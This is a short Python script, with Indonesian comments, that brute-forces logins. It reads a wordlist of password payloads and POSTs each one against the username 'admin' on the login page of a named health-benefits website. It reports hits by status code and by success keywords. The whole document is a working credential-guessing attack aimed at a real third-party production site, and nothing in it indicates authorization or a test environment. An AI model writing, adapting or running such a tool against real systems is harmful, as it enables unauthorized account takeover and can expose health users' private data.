import requests

def read_payloads(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8') as f:
            return f.read().splitlines()
    except Exception as e:
        print(f"[!] Error membaca file payload: {e}")
        return []

def fuzz_password(url, payloads, fixed_username):
    success_keywords = ["welcome", "dashboard", "success", "logged in", "logoff", "my account"]
    
    for pwd in payloads:
        data = {
            "username": fixed_username,
            "password": pwd,
            "__EVENTTARGET": "",
            "__EVENTARGUMENT": "",
            "__VIEWSTATE": "",
        }

        try:
            response = requests.post(url, data=data, timeout=10, allow_redirects=False)
            content = response.text.lower()

            if response.status_code != 302 or any(kw in content for kw in success_keywords):
                print(f"[SUCCESS] USER: '{fixed_username}' | PASS: '{pwd}' | Status: {response.status_code} | Length: {len(response.text)}")
        except requests.RequestException as e:
            print(f"[!] Error PASS='{pwd}': {e}")

def main():
    url = "https://visionbenefits.envolvehealth.com/logon.aspx"
    payload_file = "C:\\Users\\Darel\\dalfox\\payload.txt"
    fixed_username = "admin"  # ← Ganti sesuai target

    payloads = read_payloads(payload_file)
    if not payloads:
        print("[!] Tidak ada payload ditemukan.")
        return

    fuzz_password(url, payloads, fixed_username)

if __name__ == "__main__":
    main()
